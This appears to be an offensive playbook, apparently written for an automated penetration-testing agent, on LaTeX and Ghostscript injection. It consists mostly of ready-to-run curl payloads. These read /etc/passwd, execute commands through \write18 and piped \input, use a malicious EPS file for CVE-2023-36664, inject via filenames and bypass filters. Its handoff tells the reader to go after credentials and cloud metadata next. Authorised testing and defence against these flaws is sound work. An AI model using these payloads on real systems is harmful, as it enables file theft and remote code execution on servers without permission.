# LaTeX / Ghostscript Injection

## Recording Proxy
ALL attack traffic MUST go through the recording MITM proxy:
`export http_proxy=http://127.0.0.1:8788 https_proxy=http://127.0.0.1:8788`
Add `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` to curl commands.

## HexBrain Intelligence
```
GET https://hexbrainai.com/api/v1/payloads?category=latex-injection&limit=20
Authorization: Bearer <hexbrain_api_key>
```
HexBrain calls go DIRECT (no recording proxy).

---

## Overview

LaTeX injection occurs when user input is included in LaTeX documents that are compiled
server-side (PDF generation, invoice creation, certificate generation, etc.). LaTeX has
built-in commands for file reading and command execution, making injection a path to
RCE or sensitive file disclosure.

Ghostscript injection similarly exploits PostScript/PDF processing libraries to achieve
file read or command execution when processing user-supplied documents.

## When to Use

- Application generates PDFs from user input (invoices, reports, certificates, resumes)
- File upload accepts `.tex`, `.ps`, `.eps`, or processes them server-side
- Error messages mention LaTeX, pdflatex, XeLaTeX, or Ghostscript
- PDF metadata shows LaTeX/TeX engine origin

## Phase 1 — Detect LaTeX Processing

```bash
# Check if PDF generation exists
curl -s "$TARGET/api/generate-pdf" -d "content=test" -o test.pdf
exiftool test.pdf 2>/dev/null | grep -iE "creator|producer|latex|tex|ghostscript"

# Test LaTeX expression evaluation
curl -s "$TARGET/api/generate-pdf" -d "name=\$2+2\$"
# If PDF shows "4" instead of "$2+2$" → LaTeX processing confirmed

# Test for LaTeX error messages
curl -s "$TARGET/api/generate-pdf" -d "content=\invalid{command}"
```

## Phase 2 — File Read via LaTeX

```bash
# \input command (most common)
curl -s "$TARGET/api/generate" -d 'content=\input{/etc/passwd}' -o output.pdf

# \include command
curl -s "$TARGET/api/generate" -d 'content=\include{/etc/passwd}'

# \lstinputlisting (requires listings package)
curl -s "$TARGET/api/generate" -d 'content=\lstinputlisting{/etc/passwd}'

# Read file and display inline
curl -s "$TARGET/api/generate" -d 'content=\newread\file\openin\file=/etc/passwd\read\file to\line\text{\line}\closein\file'

# Verbatim file inclusion
curl -s "$TARGET/api/generate" -d 'content=\verbatiminput{/etc/passwd}'
```

## Phase 3 — Command Execution via LaTeX

```bash
# \write18 (requires shell-escape enabled)
curl -s "$TARGET/api/generate" -d 'content=\immediate\write18{id > /tmp/latex_rce.txt}\input{/tmp/latex_rce.txt}'

# \input with pipe (some engines)
curl -s "$TARGET/api/generate" -d 'content=\input{|id}'

# Using \catcode to bypass filters
curl -s "$TARGET/api/generate" -d 'content=\catcode`\\=12\input{|id}'
```

## Phase 4 — Ghostscript Injection

```bash
# CVE-2023-36664 (Ghostscript command execution via pipe)
# Create malicious EPS file
cat > /tmp/evil.eps << 'EOF'
%!PS
(%pipe%id) (r) file
EOF

# Upload for processing
curl -s "$TARGET/api/convert" -F "file=@/tmp/evil.eps" -o output.pdf

# Ghostscript via filename injection
curl -s "$TARGET/api/process" -F "file=@image.png;filename=%pipe%id"
```

## Phase 5 — Filter Bypass

```bash
# If \input is blocked
# Use \openin/\read
curl -s "$TARGET/api/generate" -d 'content=\newread\myfile\openin\myfile=/etc/hostname\read\myfile to\content\content\closein\myfile'

# Unicode/encoding bypass
curl -s "$TARGET/api/generate" -d 'content=^^5cinput{/etc/passwd}'  # ^^5c = backslash

# Nested commands
curl -s "$TARGET/api/generate" -d 'content=\def\x{\input}\x{/etc/passwd}'
```

## Phase 6 — Validation

```bash
# Step 1: Confirm LaTeX processing
curl -s "$TARGET/api/generate" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -d 'content=$2+2$' -o test.pdf

# Step 2: Attempt file read
curl -s "$TARGET/api/generate" \
  --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -d 'content=\input{/etc/hostname}' -o read.pdf

# Step 3: Check output for file content
pdftotext read.pdf - 2>/dev/null | head
```

## Severity Classification

| Finding | Severity |
|---|---|
| Command execution via \write18 or Ghostscript | Critical |
| Sensitive file read (/etc/shadow, app config, DB creds) | High–Critical |
| Non-sensitive file read (/etc/hostname, /etc/passwd) | Medium |
| LaTeX processing confirmed but no file read/RCE | Low |
| Ghostscript version vulnerable to known CVE | High |

## References

- HackTricks: Formula/CSV/Doc/LaTeX/GhostScript Injection
- Ghostscript CVE-2023-36664, CVE-2024-29510
- LaTeX injection to RCE (Synacktiv research)
- OWASP: Server-Side Includes / LaTeX injection

## Handoff

After confirming LaTeX/Ghostscript injection:
- RCE achieved → document full chain, check cloud metadata
- File read achieved → target sensitive files (config, credentials, keys)
- Run `triage-validation` on the finding
